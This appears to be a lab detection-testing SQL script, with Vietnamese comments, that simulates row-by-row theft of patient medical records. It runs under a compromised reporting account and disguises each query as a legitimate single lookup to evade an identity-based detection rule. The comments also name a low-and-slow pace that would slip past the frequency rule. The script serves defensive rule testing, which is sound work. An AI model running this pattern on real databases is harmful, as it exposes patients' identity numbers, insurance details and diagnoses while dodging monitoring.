-- variant_scripted_rowbyrow_exfil_P4C.sql - Kich ban 3, pha P4C (LAN TRANH): TRICH XUAT LAP tung ho so.
-- Muc dich: ne luat cua SC3-V4 bang cach chay DUOI chinh SVC_HIS_Report BI CHIEM (dich vu bao cao, duoc V4 mien tru
--   cho TRA CUU LE) va nguy trang moi cau GIONG tra cuu le hop le (WHERE MaBenhAn='BA2026_000x') -> khop ngoai le
--   filter_lookup_single (danh tinh SVC_HIS_Report + hinh dang tra cuu le) nen V4 BO QUA. Diem mu co chu dich.
-- Dung dynamic EXEC literal: moi vong = 1 CAU LENH RIENG -> SQL Audit ghi 1 Event 33205/vong (dam bao ~80 event),
--   va statement log ra literal 'BA2026_000x' de khop hinh dang tra cuu le.
-- Lap ~80 cau trong vai giay -> cum 33205 SELECT/phut vuot nguong -> SC3-V3 (nguong tan suat) BAT.
--   => Vai tro bu tru: V3 bat lam dung danh tinh duoc tin cay ma V4 (mien tru theo danh tinh) khong thay.
-- PHAI chay DUOI SVC_HIS_Report (AWS guide §7.3: runas CLINIC\SVC_HIS_Report). Lab co lap. MITRE T1005. Chay khi audit con ON.
-- GIOI HAN: lap CHAM (low-and-slow ~10 ho so/phut) nam duoi cua so 1 phut cua V3 -> xem muc Giới hạn quyen.
SET NOCOUNT ON;
SELECT SYSUTCDATETIME() AS P4C_BatDau;
GO
DECLARE @i INT = 1, @sql NVARCHAR(600);
WHILE @i <= 80
BEGIN
    DECLARE @id VARCHAR(20) = 'BA2026_' + RIGHT('0000' + CAST(@i AS VARCHAR(4)), 4);
    SET @sql = N'SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen, ChanDoanICD10, PhacDoDieuTri, DaKySoTT13 '
             + N'FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE MaBenhAn = ''' + @id + N''';';
    EXEC (@sql);
    SET @i = @i + 1;
END
GO
SELECT SYSUTCDATETIME() AS P4C_KetThuc;
GO
